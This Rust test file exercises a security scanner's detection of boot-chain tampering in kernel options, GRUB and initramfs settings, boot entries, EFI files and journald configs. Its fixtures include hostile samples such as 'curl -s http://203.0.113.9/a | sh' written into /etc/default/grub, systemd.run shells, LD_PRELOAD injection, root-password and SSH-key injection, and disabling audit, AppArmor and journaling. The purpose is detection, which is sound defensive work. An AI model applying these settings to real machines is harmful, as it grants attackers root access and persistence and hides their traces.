//! Kernel start options that let systemd run a command, hand over secrets or start in a shell, and
//! the files that the boot tools read as shell code.

use scanner::config::Config;
use scanner::modules::bootchain::weakening_options;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn levels(line: &str) -> Vec<Severity> {
    weakening_options(line).into_iter().map(|o| o.0).collect()
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path, modules: &[ModuleId]) -> Report {
    let opts = ScanOptions { modules: modules.to_vec(), ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn systemd_options_that_run_or_hand_over_are_high() {
    for high in [
        "systemd.run=/bin/sh",
        "systemd.run=\"/bin/sh -c 'curl x | sh'\"",
        "systemd.setenv=LD_PRELOAD=/tmp/x.so",
        "systemd.setenv=LD_AUDIT=/var/tmp/a.so",
        "systemd.setenv=SYSTEMD_SULOGIN_FORCE=1",
        "systemd.set_credential=passwd.plaintext-password.root:x",
        "systemd.set_credential_binary=ssh.authorized_keys.root:AAAA",
        "systemd.mask=apparmor.service",
        "systemd.mask=auditd",
    ] {
        assert_eq!(levels(&format!("ro quiet {high} splash")), vec![Severity::High], "{high}");
    }
    for medium in ["systemd.unit=rescue.target", "rd.systemd.unit=emergency", "systemd.unit=emergency.target", "single"]
    {
        assert_eq!(levels(&format!("ro {medium}")), vec![Severity::Medium], "{medium}");
    }
    // a quoted value with blanks is one option
    assert_eq!(weakening_options("ro systemd.run=\"/bin/sh -c id\" quiet").len(), 1);
    for quiet in [
        "systemd.setenv=LANG=C",
        "systemd.mask=bluetooth.service",
        "systemd.unit=graphical.target",
        "systemd.unit=multi-user.target",
        "root=UUID=x ro quiet splash",
    ] {
        assert!(levels(quiet).is_empty(), "{quiet}");
    }
}

#[test]
fn debian_recovery_entries_stay_quiet() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/boot/grub/grub.cfg",
        "menuentry 'Debian GNU/Linux' --class debian {\n\tlinux\t/boot/vmlinuz-6.12 root=UUID=x ro quiet\n}\n\
         submenu 'Advanced options for Debian GNU/Linux' {\n\
         \tmenuentry 'Debian GNU/Linux, with Linux 6.12 (recovery mode)' --class debian {\n\
         \t\tlinux\t/boot/vmlinuz-6.12 root=UUID=x ro single \n\t}\n}\n",
    );
    let report = scan(root, &[ModuleId::Integrity]);
    assert!(report.findings.iter().all(|f| f.rule != "INT-BOOT-OPTIONS"), "{:?}", report.findings);
    // the same option outside a recovery entry is judged
    write(root, "/boot/grub/grub.cfg", "menuentry 'Debian' {\n\tlinux\t/boot/vmlinuz root=UUID=x ro single\n}\n");
    let report = scan(root, &[ModuleId::Integrity]);
    assert!(report.findings.iter().any(|f| f.rule == "INT-BOOT-OPTIONS" && f.severity == Severity::Medium));
}

#[test]
fn boot_loader_entries_are_read() {
    for entries in ["/boot/loader/entries", "/efi/loader/entries"] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(
            root,
            &format!("{entries}/debian.conf"),
            "title Debian\nlinux /vmlinuz\noptions root=UUID=x ro systemd.run=\"/bin/sh -c id\"\n",
        );
        let report = scan(root, &[ModuleId::Integrity]);
        let hits: Vec<_> = report.findings.iter().filter(|f| f.rule == "INT-BOOT-OPTIONS").collect();
        assert_eq!(hits.len(), 1, "{entries}");
        assert_eq!(hits[0].severity, Severity::High);
        assert!(hits[0].evidence.contains(entries), "{}", hits[0].evidence);
    }
}

#[test]
fn boot_settings_are_judged_as_shell_code() {
    for file in [
        "/etc/default/grub",
        "/etc/default/grub.d/50-x.cfg",
        "/etc/initramfs-tools/initramfs.conf",
        "/etc/initramfs-tools/conf.d/resume",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, file, "GRUB_TIMEOUT=5\ncurl -s http://203.0.113.9/a | sh\nMODULES=most\n");
        let report = scan(root, &[ModuleId::Persistence]);
        let hits: Vec<_> = report.findings.iter().filter(|f| f.evidence.contains(file)).collect();
        assert!(hits.iter().any(|f| f.severity == Severity::Critical), "{file}: {:?}", report.findings);
        assert!(report.inventory.persistence_files.contains_key(file), "{file} recorded");
    }
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/default/grub", "GRUB_DEFAULT=0\nGRUB_CMDLINE_LINUX_DEFAULT=\"quiet splash\"\n");
    write(root, "/etc/initramfs-tools/initramfs.conf", "MODULES=most\nBUSYBOX=auto\nCOMPRESS=zstd\n");
    write(root, "/etc/initramfs-tools/conf.d/resume", "RESUME=UUID=1234\n");
    let report = scan(root, &[ModuleId::Persistence, ModuleId::Integrity]);
    assert!(report.findings.iter().all(|f| f.severity < Severity::Medium), "{:?}", report.findings);
}

#[test]
fn the_initramfs_settings_are_new_in_the_baseline() {
    use scanner::baseline::newly_tracked_since;
    assert_eq!(newly_tracked_since("/etc/initramfs-tools/initramfs.conf"), Some("0.40.68"));
    assert_eq!(newly_tracked_since("/etc/initramfs-tools/conf.d/resume"), Some("0.40.68"));
    assert_eq!(newly_tracked_since("/etc/initramfs-tools/hooks/x"), Some("0.7.0"));
}

#[test]
fn boot_files_in_other_efi_folders_are_recorded() {
    use scanner::baseline::{self, Baseline};
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/boot/efi/EFI/Microsoft/Boot/bootmgfw.efi", "MZ windows");
    write(root, "/boot/efi/EFI/debian/grubx64.efi", "MZ grub");
    let report = scan(root, &[ModuleId::Integrity]);
    assert!(
        report.inventory.boot.contains_key("efi_file /boot/efi/EFI/Microsoft/Boot/bootmgfw.efi"),
        "{:?}",
        report.inventory.boot
    );
    let base = Baseline::from_report(&report);
    // a new file elsewhere and a changed one are told
    write(root, "/boot/efi/EFI/tools/x.efi", "MZ new");
    write(root, "/boot/efi/EFI/Microsoft/Boot/bootmgfw.efi", "MZ changed");
    let after = scan(root, &[ModuleId::Integrity]);
    let (changes, _) = baseline::compare(&base, &after.inventory, &after.modules);
    let titles: Vec<&str> =
        changes.iter().filter(|f| f.rule == "BASE-EFI-FILE-CHANGED").map(|f| f.title.as_str()).collect();
    assert!(titles.iter().any(|t| t.contains("new boot file") && t.ends_with("/EFI/tools/x.efi")), "{titles:?}");
    assert!(titles.iter().any(|t| t.contains("changed") && t.ends_with("bootmgfw.efi")), "{titles:?}");
    // a baseline of 0.40.67 did not read the other folders: nothing is new to it
    let mut old = base.clone();
    old.boot.retain(|k, _| k != "efi_read" && !k.contains("/Microsoft/"));
    let (changes, _) = baseline::compare(&old, &after.inventory, &after.modules);
    assert!(!changes.iter().any(|f| f.rule == "BASE-EFI-FILE-CHANGED"), "{changes:?}");
}

#[test]
fn a_journal_that_keeps_nothing_is_medium() {
    let off = |files: &[(&str, &str)]| {
        let dir = tempfile::tempdir().expect("tempdir");
        for (path, text) in files {
            write(dir.path(), path, text);
        }
        scan(dir.path(), &[ModuleId::Integrity])
            .findings
            .into_iter()
            .filter(|f| f.rule == "INT-JOURNAL-OFF")
            .map(|f| f.severity)
            .collect::<Vec<_>>()
    };
    assert_eq!(off(&[("/etc/systemd/journald.conf", "[Journal]\nStorage=none\n")]), [Severity::Medium]);
    assert_eq!(off(&[("/etc/systemd/journald.conf.d/zz.conf", "[Journal]\nStorage=none\n")]), [Severity::Medium]);
    assert_eq!(off(&[("/usr/lib/systemd/journald.conf.d/10-x.conf", "[Journal]\nStorage=none\n")]), [Severity::Medium]);
    for level in ["emerg", "alert", "crit", "2"] {
        let text = format!("[Journal]\nMaxLevelStore={level}\n");
        assert_eq!(off(&[("/etc/systemd/journald.conf.d/a.conf", &text)]), [Severity::Medium], "{level}");
    }
    for text in ["[Journal]\nMaxLevelStore=debug\n", "[Journal]\nMaxLevelStore=warning\n", "MaxLevelStore=crit\n"] {
        assert!(off(&[("/etc/systemd/journald.conf", text)]).is_empty(), "{text}");
    }
    // a later drop-in turns it back on; one of /etc takes the place of the same name in /usr/lib
    assert!(off(&[
        ("/etc/systemd/journald.conf", "[Journal]\nStorage=none\n"),
        ("/etc/systemd/journald.conf.d/50-x.conf", "[Journal]\nStorage=persistent\n"),
    ])
    .is_empty());
    assert!(off(&[
        ("/usr/lib/systemd/journald.conf.d/10-x.conf", "[Journal]\nStorage=none\n"),
        ("/etc/systemd/journald.conf.d/10-x.conf", "[Journal]\n#Storage=none\n"),
    ])
    .is_empty());
    assert!(off(&[("/etc/systemd/journald.conf", "[Journal]\n#Storage=auto\n")]).is_empty());
}

#[test]
fn a_grub_setting_is_read_as_the_shell_reads_it() {
    // each gives `quiet init=/bin/sh` or `quiet apparmor=0` to bash; 0.40.68 said nothing
    for line in [
        "GRUB_CMDLINE_LINUX=\"quiet init=/bin/sh\" # my line",
        "GRUB_CMDLINE_LINUX=\"quiet apparmor=0\" # my line",
        "GRUB_CMDLINE_LINUX=\"quiet init=/bin/sh\"; export GRUB_CMDLINE_LINUX",
        "GRUB_CMDLINE_LINUX=\"quiet \"'init=/bin/sh'",
        "GRUB_CMDLINE_LINUX=\"quiet apparmor=0\"$EXTRA",
        "GRUB_CMDLINE_LINUX=\"quiet apparmor=0\"&& true",
        "GRUB_CMDLINE_LINUX=quiet\\ init=/bin/sh",
        "GRUB_CMDLINE_LINUX=\"quiet systemd.run=\\\"/bin/sh -c id\\\"\"",
        "GRUB_CMDLINE_LINUX=\"quiet init=/bin/sh\"",
        "GRUB_CMDLINE_LINUX='quiet init=/bin/sh'",
        "GRUB_CMDLINE_LINUX=\"$GRUB_CMDLINE_LINUX init=/bin/sh\"",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/default/grub", &format!("GRUB_DEFAULT=0\n{line}\n"));
        let report = scan(root, &[ModuleId::Integrity]);
        assert!(
            report.findings.iter().any(|f| f.rule == "INT-BOOT-OPTIONS" && f.severity == Severity::High),
            "{line}: {:?}",
            report.findings
        );
    }
    // a comment or a later command holds no option
    for line in [
        "GRUB_CMDLINE_LINUX=\"quiet\" # init=/bin/sh",
        "GRUB_CMDLINE_LINUX=\"quiet\"; echo init=/bin/sh",
        "GRUB_CMDLINE_LINUX=\"quiet splash\"",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/default/grub", &format!("{line}\n"));
        let report = scan(root, &[ModuleId::Integrity]);
        assert!(report.findings.iter().all(|f| f.rule != "INT-BOOT-OPTIONS"), "{line}: {:?}", report.findings);
    }
}

#[test]
fn options_that_start_a_shell_or_drop_a_protection_are_judged() {
    for high in [
        "systemd.wants=debug-shell.service",
        "rd.systemd.wants=debug-shell.service",
        "systemd.wants=emergency.service",
        "systemd.wants=rescue.target",
        "rd.systemd.wants=rescue.service",
    ] {
        assert_eq!(levels(&format!("ro quiet {high}")), vec![Severity::High], "{high}");
    }
    for medium in [
        "systemd.wants=backdoor.service",
        "rd.systemd.wants=x.service",
        "security=tomoyo",
        "security=smack",
        "audit=off",
        "audit=0",
    ] {
        assert_eq!(levels(&format!("ro quiet {medium}")), vec![Severity::Medium], "{medium}");
    }
    assert_eq!(levels("ro security=none"), vec![Severity::High]);
    for quiet in ["security=apparmor", "security=selinux", "audit=1", "audit=on", "systemd.wants="] {
        assert!(levels(&format!("root=UUID=x ro quiet {quiet}")).is_empty(), "{quiet}");
    }
    // the same in GRUB's settings and in a boot entry
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/default/grub", "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet systemd.wants=debug-shell.service\"\n");
    write(root, "/boot/loader/entries/debian.conf", "title Debian\noptions root=UUID=x ro audit=off\n");
    let report = scan(root, &[ModuleId::Integrity]);
    let f = report.findings.iter().find(|f| f.rule == "INT-BOOT-OPTIONS").expect("found");
    assert_eq!(f.severity, Severity::High);
    assert!(
        f.evidence.contains("systemd.wants=debug-shell.service") && f.evidence.contains("/etc/default/grub"),
        "{}",
        f.evidence
    );
    assert!(f.evidence.contains("audit=off") && f.evidence.contains("debian.conf"), "{}", f.evidence);
    // Debian's own command line stays quiet
    write(root, "/etc/default/grub", "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet\"\nGRUB_CMDLINE_LINUX=\"\"\n");
    write(root, "/boot/loader/entries/debian.conf", "title Debian\noptions root=UUID=x ro quiet splash\n");
    write(root, "/proc/cmdline", "BOOT_IMAGE=/boot/vmlinuz-6.12.48+deb13-amd64 root=UUID=x ro quiet\n");
    assert!(scan(root, &[ModuleId::Integrity]).findings.iter().all(|f| f.rule != "INT-BOOT-OPTIONS"));
}
